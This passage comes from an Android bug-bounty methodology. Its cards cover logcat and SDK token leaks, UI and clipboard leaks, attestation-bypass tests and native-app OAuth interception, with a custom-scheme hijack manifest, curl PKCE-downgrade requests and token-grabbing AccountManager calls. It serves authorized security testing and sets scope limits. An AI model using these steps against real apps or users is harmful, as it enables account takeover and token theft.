6. **Logs and third-party SDKs.** `adb logcat -c`, run the flows, then `adb logcat -d --pid=$(adb shell pidof -s <pkg>) > evidence/logcat.txt; grep -Ei 'token|bearer|password|otp|eyJ|BBCANARY' evidence/logcat.txt`. Other apps can't read logcat since Android 4.1, so the stronger rung is in Burp: Crashlytics/Sentry/Firebase Analytics/AppsFlyer payloads that carry tokens, PII or the canary to third parties. Expect the canary or token inside an SDK request body.
7. **UI leaks.** Open the OTP or card screen, press Recents, then `adb shell screencap -p /sdcard/r.png && adb pull /sdcard/r.png evidence/`. Visible content means `FLAG_SECURE` is missing. Keyboard cache: type a canary into the sensitive field, then check whether it appears as a Gboard suggestion in another app, or (root) in `/data/data/com.google.android.inputmethod.latin/databases/` (verify; the file names vary by Gboard version). Clipboard: if the app copies an OTP or token, any app can read it on Android 9 and below; from Android 10 only the foreground app or default IME can, Android 12+ shows a "pasted from your clipboard" toast, and on Android 13+ the app should mark the clip with `ClipDescription.EXTRA_IS_SENSITIVE`. Note lock-screen notifications that show OTPs.
8. **At-rest crypto check.** If stored values are encrypted, use jadx/Frida to see where the key lives. A `SecretKeySpec` literal or a SQLCipher passphrase constant (`openOrCreateDatabase(path, "<pass>", null)`) means trivially decryptable. `EncryptedSharedPreferences`/Keystore-wrapped keys are correct.

**Oracle:** on a fresh install, the validator logs in as B, runs the documented flow, then performs the single extraction step (backup → `tar`, `ls /sdcard/...`, or the SDK request in Burp). The validator finds the value at the stated path, with its prefix matching B's current token as seen in Burp, or finds the canary. **Negative controls:** the same extraction after logout, or on the screen that sets `FLAG_SECURE`, shows the value absent or the screen blank. For revocation, the pre-logout token gets 200 while a garbage token gets 401.

**Floor:**
- Touch only B's data and the operator's own devices.
- Redact tokens to prefix and length in all evidence, and rotate B's password and sessions after the test.
- Use canaries and test card numbers, never real ones.
- Never upload sandbox dumps or backups anywhere.
- The backup restore goes onto the operator's own second device only.

**Bypasses / variants:**
- Realm (`*.realm`, use `strings`/Realm Studio), Room/SQLite WAL files (`-wal` holds deleted rows), Firebase offline persistence DBs, WebView `Cache/` and `Service Worker/` dirs.
- AccountManager tokens in `/data/system_ce/0/accounts_ce.db` (root): `sqlite3 … 'select a.type,t.type,length(t.authtoken) from authtokens t join accounts a on a._id=t.accounts_id'`.
- Device-protected storage (`/data/user_de/`) is readable before first unlock, so secrets must never live there.
- Screenshots or thumbnails cached in `cache/`, PDF exports written to `Download/`, and `printStackTrace` dumps containing request bodies.

**Related:** [hacking-jwt-json-web-tokens](../../../methodology/cards/vuln/hacking-jwt-json-web-tokens.md) · [account-takeover](../../../methodology/cards/vuln/account-takeover.md) · [github-leaked-secrets](../../../methodology/cards/recon/github-leaked-secrets.md) · skills `sec-88`, `jwt`, `evidence-hygiene`

**Sources:** https://3bdo-fathi.github.io/posts/mobile-pentesting-guide-chapter-1/ · https://3bdo-fathi.github.io/posts/android-security-internals-chapter-7/ · https://3bdo-fathi.github.io/posts/android-security-internals-chapter-10/ · https://3bdo-fathi.github.io/posts/android-security-internals-chapter-4/ · https://3bdo-fathi.github.io/posts/android-security-internals-chapter-8/ · https://3bdo-fathi.github.io/posts/bug-bounty-bootcamp-part-23-hacking-android-apps/ · https://3bdo-fathi.github.io/posts/osint-techniques-chapter-21/

---

<a id="client-integrity-attestation-trust"></a>
## Client-integrity / attestation trust
**Fire when you see:**
- Request headers: `X-Integrity-Token`, `X-Play-Integrity`, `X-Firebase-AppCheck`, `X-Device-Attestation`, `X-Signature`/`X-Nonce`/`X-Timestamp`, `X-Device-Id`.
- Body fields: `integrityToken`, `attestation`/`certificateChain` (an array of base64 DER), `deviceToken`, `installation_id`, plaintext `is_rooted`/`isEmulator`/`deviceIntegrity`.
- Routes: `/attest`, `/nonce`, `/challenge`, `/device/register`, `/device/bind`.
- In jadx: `IntegrityManagerFactory`, `requestIntegrityToken`, `StandardIntegrityManager`, `setAttestationChallenge`, `FirebaseAppCheck`, `SafetyNet…attest(`.
- Behaviour: "Unsupported device" refusals from the **server**, and step-up skipped on "trusted devices".

**Why it matters / ceiling:** if the server trusts device-side claims, scripted, emulated or rooted clients get past whatever the gate protects: anti-fraud and anti-bot limits, sign-up or promo controls, and device binding used as a second factor (password-only login, i.e. MFA bypass). Rate it honestly: missing attestation alone is usually Informational. Severity comes from the gated action you demonstrate falling.

**Test steps:**
1. **P0 precondition.** Capture the full flow on the operator device with A (and B for binding tests): the nonce/challenge fetch, the token or chain sent, and the **protected** call. Name what the gate protects. Classify the token: a Play Integrity token is opaque (classic: a JWE; standard: an opaque string) and only the server can decode it through `playintegrity.googleapis.com/v1/<pkg>:decodeIntegrityToken`. A readable JSON verdict or boolean in the request means the client decides. → Step 2.
2. **Strip.** Replay the protected request as A in four single-variable versions: header removed, empty value, `null`, `AAAA`. Expect a rejection (`401`/`403`/`integrity_failed`). A 200 with the same effect means it is not enforced. → Step 9.
3. **Freshness and binding.** Reuse an hours-old token or nonce on a new request. Reuse A's token on B's session (both controlled). Fire the same nonce twice (pick a read-only or idempotent protected call for replays, so nothing is created twice). Swap the token between two different protected actions (`requestHash` binding). Expect each to be rejected. Acceptance means the token isn't bound to time, account or request.
4. **Client-decided verdicts and downgrades.** Where the body carries `is_rooted:false`/`"deviceIntegrity":"MEETS_DEVICE_INTEGRITY"`, run the app on the rooted AVD and see whether the server takes the client's value as is. Try downgrades: `X-App-Version: <old>`, `platform=web|ios`, or the web/GraphQL twin of the same action without the header. Expect the legacy or twin path to skip attestation.
5. **Key-attestation chains.** Decode the leaf: `echo <b64> | base64 -d > leaf.der; openssl asn1parse -inform DER -in leaf.der | grep -A2 '1.3.6.1.4.1.11129.2.1.17'`, then read `attestationSecurityLevel`, `attestationChallenge` and `attestationApplicationId`. On an AVD (software keymaster) generate the chain, or one with a challenge ≠ the server nonce, and submit it. Expect a rejection. Accepting `Software` level, a mismatched challenge, or another package's chain means the server doesn't check the chain to the Google roots, the hardware-enforced list, or freshness.
6. **Device binding as a factor.** As B (controlled), log in from a fresh device id and expect OTP step-up. Then replay with B's previously bound `X-Device-Id`/`deviceToken` value. If step-up is skipped, the device id is a client-chosen bearer value → [2fa-bypass](../../../methodology/cards/vuln/2fa-bypass.md). If binding uses a keypair, check whether `/device/register` accepts a new public key on an existing session **without** step-up.
7. **Request-signing semantics.** With the key from [Frida](#frida-objection-instrumentation) step 4 (an app-embedded key authenticates the *app*, not the user): replay an identical signed **read-only** request 10+ minutes later (never replay a signed state-changing call). Acceptance means no timestamp or nonce window. Change one body field without re-signing, on a read-only call or a harmless field on A's own object; acceptance means signing isn't enforced.
8. **Firebase App Check.** Call the Firestore/RTDB/Cloud Functions endpoints the app uses with `X-Firebase-AppCheck` removed. Data back means App Check is unenforced (monitoring mode). Also grep logcat and the APK for an App Check **debug** provider (`DebugAppCheckProviderFactory`, "Enter this debug secret into the allow list"). A shipped debug token is a secret: report it, never use it.
9. **Impact rung.** The operator runs the gated action **once** from curl with no or stale attestation, for example one promo redemption on A (only a promo the program allows testing on, with operator approval), one step-up-free login on B, or one rate-limited OTP send past the device cap. Expect the same server effect as the legitimate client. → Stop and hand off to validation.

**Oracle:** the validator replays the protected request from curl. Baseline: a fresh, valid token gives 200 and the effect. Variant: one variable changed (header removed, stale token, or A↔B swap) gives the same 200 and effect, and replays give the same result each time. **Negative control:** on the same endpoint, a deliberately broken session cookie or malformed body gets rejected, which shows the server does validate input and the variant passed because attestation was ignored.

**Floor:**
- Never use leaked keyboxes, third-party attestation keys, or "integrity fix" modules built on stolen certificates.
- No farming: one sign-up, one redemption or one OTP proves the gap.
- Move no money beyond the minimum on the operator's own accounts, and only with operator approval.
- B is controlled.
- Debug tokens and embedded keys are reported, never reused beyond what the operator signs off.

**Bypasses / variants:**
- The verdict is cached per device id (attest once, then trusted forever), so check whether a new install with a copied id inherits trust.
- `appRecognitionVerdict: UNRECOGNIZED_VERSION` or `appLicensingVerdict: UNLICENSED` gets ignored, which lets a repackaged app through.
- The nonce endpoint returns a predictable value (a timestamp or counter) or one not bound to the session.
- The iOS path (`platform=ios`, DeviceCheck/App Attest) is unimplemented server-side while Android is enforced.
- The clock-skew window is too wide on signed timestamps, or the header is enforced on the main host but not on `api-v1.`/legacy hosts.

**Related:** [web-api-pentesting](../../../methodology/cards/vuln/web-api-pentesting.md) · [2fa-bypass](../../../methodology/cards/vuln/2fa-bypass.md) · [business-logic-vulnerabilities](../../../methodology/cards/vuln/business-logic-vulnerabilities.md) · [rate-limit-bypass](../../../methodology/cards/vuln/rate-limit-bypass.md) · [captcha-bypass](../../../methodology/cards/vuln/captcha-bypass.md) · [registration-vulnerabilities](../../../methodology/cards/vuln/registration-vulnerabilities.md) · [firebase-realtime-database](../../../methodology/cards/vuln/firebase-realtime-database.md) · skills `business-logic`, `mfa-bypass`, `rate-limit-bypass`, `sec-88`

**Sources:** https://3bdo-fathi.github.io/posts/android-security-internals-chapter-7/ · https://3bdo-fathi.github.io/posts/android-security-internals-chapter-13/ · https://3bdo-fathi.github.io/posts/mobile-pentesting-playbook-tls-pinning-bypass/ · https://3bdo-fathi.github.io/posts/android-security-internals-chapter-5/ · https://3bdo-fathi.github.io/posts/android-security-internals-chapter-10/

---

<a id="native-app-oauth"></a>
## Native-app OAuth
**Fire when you see:**
- In the app's `/authorize` request: `redirect_uri=<scheme>://…`, `com.example.app:/oauth2redirect`, `http://127.0.0.1:<port>/`, or an https App Link callback. Also `code_challenge` absent or `code_challenge_method=plain`, and `response_type=token`.
- In the manifest: `net.openid.appauth.RedirectUriReceiverActivity` with `appAuthRedirectScheme`, MSAL `msauth://<pkg>/<sig-hash>`, and the Auth0 scheme `<pkg>://<tenant>.auth0.com/android/<pkg>/callback`.
- Login rendered inside the app (no Custom Tab URL bar, a jadx `WebView` loading `/authorize`, `setUserAgentString` stripping `; wv`).
- Account plumbing: `AbstractAccountAuthenticator`, `res/xml/authenticator.xml`, an exported login activity with `setResult(` token extras, magic-link or email-verify links that open the app, and a `client_secret` in the APK.

**Why it matters / ceiling:** a malicious app on B's device, or a web page through an unverified link, receives B's authorization code or token and redeems it. That is full ATO of B. Rate it honestly: custom-scheme interception needs an attacker app installed plus a chooser tap, and with PKCE enforced an intercepted code is useless (blocked-by-control). Embedded-WebView login is phishing surface, Informational unless it is chained.

**Test steps:**
1. **P0 precondition.** Capture A's full login on the operator device: the authorize URL, the redirect, and the `/token` body (`grant_type=authorization_code&code=…&code_verifier=…&client_id=…&redirect_uri=…`). Note the registered scheme in the manifest and whether a `client_secret` is sent (that goes to the oauth card's P1.3). The generic PKCE downgrade (stripping `code_challenge` at authorize) is already in [oauth-to-account-takeover](../../../methodology/cards/vuln/oauth-to-account-takeover.md) P2.3. The steps below are the native-client delta.
2. **Verifier-side PKCE enforcement** (all against A's own codes, one variable each), using `curl -s https://<as>/oauth/token -d grant_type=authorization_code -d client_id=<cid> --data-urlencode 'redirect_uri=<scheme>://callback' -d code=<A_code> -d code_verifier=<variant>`:
   - (a) omit `code_verifier` for a code issued with an S256 challenge;
   - (b) a wrong 43-character verifier;
   - (c) authorize with `code_challenge_method=plain&code_challenge=<v>`, then redeem with `code_verifier=<v>`;
   - (d) redeem one code twice.
   
   Expect `invalid_grant` every time. Any token means an intercepted code is redeemable. → Step 3.
3. **Redirect-URI strictness for the mobile client_id.** Send the authorize request with only `redirect_uri` changed: `<other-scheme>://callback`, `<scheme>://evil`, `<scheme>:/callback`, `<scheme>://callback/../x`, `<scheme>evil://callback` (prefix match), `http://localhost/` vs `http://127.0.0.1/`, and a loopback with a different **path** (any port is allowed by design under RFC 8252, but host and path flex is not). Expect an error page. A code issued to a scheme the operator's helper can claim widens the hijack.
4. **Custom-scheme hijack PoC.** The helper manifest:
   ```xml
   <activity android:name=".Catch" android:exported="true"><intent-filter>
     <action android:name="android.intent.action.VIEW"/><category android:name="android.intent.category.DEFAULT"/><category android:name="android.intent.category.BROWSABLE"/>
     <data android:scheme="<scheme>" android:host="<host>"/></intent-filter></activity>
   ```
   `Catch` logs `Log.i("BBMARK", "codeLen=" + code.length() + " state=" + state)`. Start B's login once and choose the helper in the chooser. Expect the helper to receive the code and state. With PKCE enforced (step 2 clean), record **blocked-by-control** and stop. Otherwise redeem B's code **once** without a verifier, call `/userinfo`, record that `sub` equals B's, and stop.
5. **Token-returning activities and AccountManager.** In jadx, find exported activities whose `setResult(` carries `token`/`access_token`/`authtoken`. Have the helper run `startActivityForResult(new Intent().setClassName("<pkg>", "<pkg>.<LoginActivity>"), 1)` and log the result-extra **keys plus value lengths**. Expect a token returned to a zero-permission app. For authenticators: `adb shell dumpsys account` lists types. The helper (different signer) calls `AccountManager.get(ctx).getAuthToken(account, "<authTokenType>", null, activity, cb, null)`. Expect the bundle to contain `KEY_INTENT` (consent), never `KEY_AUTHTOKEN`. A token returned means silent cross-app token grant.
6. **App Link callback verification.** If the redirect is https, run `curl -s https://<cb-host>/.well-known/assetlinks.json | jq '.[].target'` against the apksigner SHA-256, and `adb shell pm get-app-links <pkg>`. Expect `verified`. If it is unverified, or the https callback page bounces to `<scheme>://cb?code=…`, step 4 applies. If the callback page puts the code into Referer, postMessage or third-party scripts, see the oauth card.
7. **Embedded-WebView login.** If `/authorize` loads in a `WebView`: check for `addJavascriptInterface`/`evaluateJavascript` on that WebView, whether a deep link can change its URL ([deep links](#android-deeplink-webview)), and whether Google sign-in in it returns `403 disallowed_useragent` or the app spoofs the UA. Report as hardening unless it is chained to a bridge or URL control.
8. **Magic links and verification tokens.** If email login or verify links open the app via a custom scheme or an unverified App Link, repeat step 4 with the link token. Also check the token is single-use and bound to the requesting device or session (replay it once after use and expect a rejection).
9. **Mobile token lifecycle.** Check the `expires_in` of access and refresh tokens, whether refresh tokens rotate (replay the pre-rotation refresh token and expect `invalid_grant` plus family revocation), and whether app logout calls `/revoke` (replay the old access token after logout). Lifecycle depth lives in the [JWT card](../../../methodology/cards/vuln/hacking-jwt-json-web-tokens.md).

**Oracle:** on a clean device with the helper installed, the validator starts B's login once and picks the helper. The helper's logcat shows `BBMARK codeLen=<n>`. One `/token` POST with that code and no or wrong verifier returns an `access_token` whose `/userinfo` `sub` equals B's known sub. **Negative control:** the same POST with a code from a flow where the AS enforces the verifier (or a fresh correct-verifier redemption by the real app afterwards) shows `invalid_grant`. With the helper uninstalled, the real app receives the redirect normally.

**Floor:**
- B is controlled.
- The helper lives only on the operator device and is never distributed.
- Redeem at most one intercepted code, then rotate B's session.
- Never use an extracted `client_secret` to mint tokens; report it.
- No phishing pages, and no capture of credentials typed into an embedded WebView (note the surface only).
- Log token lengths, never values.

**Bypasses / variants:**
- `response_type=token` or a hybrid `code id_token` delivers the token straight to the scheme, so PKCE can't help.
- The app doesn't validate `state`, so a crafted `<scheme>://callback?code=<A_code>&state=x` logs B's app into A's account (login CSRF into the app). Prove it with A↔B, both controlled.
- MSAL `msauth://<pkg>/<sig-hash>`: check whether the AS accepts a different signature hash.
- Same-vendor SSO between sibling apps via an exported `ContentProvider` or `sharedUserId` that hands out tokens ([IPC](#android-component-ipc-attacks)).
- The OIDC `nonce` is absent or unchecked in the `id_token` in native flows, so a replayed `id_token` gets accepted at a backend `/login/google`-style endpoint.

**Related:** [oauth-to-account-takeover](../../../methodology/cards/vuln/oauth-to-account-takeover.md) · [account-takeover](../../../methodology/cards/vuln/account-takeover.md) · [open-redirect](../../../methodology/cards/vuln/open-redirect.md) · [hacking-jwt-json-web-tokens](../../../methodology/cards/vuln/hacking-jwt-json-web-tokens.md) · [csrf-cross-site-request-forgery](../../../methodology/cards/vuln/csrf-cross-site-request-forgery.md) · skills `oauth`, `ato`, `jwt`, `sec-88`

**Sources:** https://3bdo-fathi.github.io/posts/android-security-internals-chapter-8/ · https://3bdo-fathi.github.io/posts/mobile-pentesting-guide-chapter-3/ · https://3bdo-fathi.github.io/posts/android-security-internals-chapter-3/ · https://3bdo-fathi.github.io/posts/bug-bounty-bootcamp-part-23-hacking-android-apps/
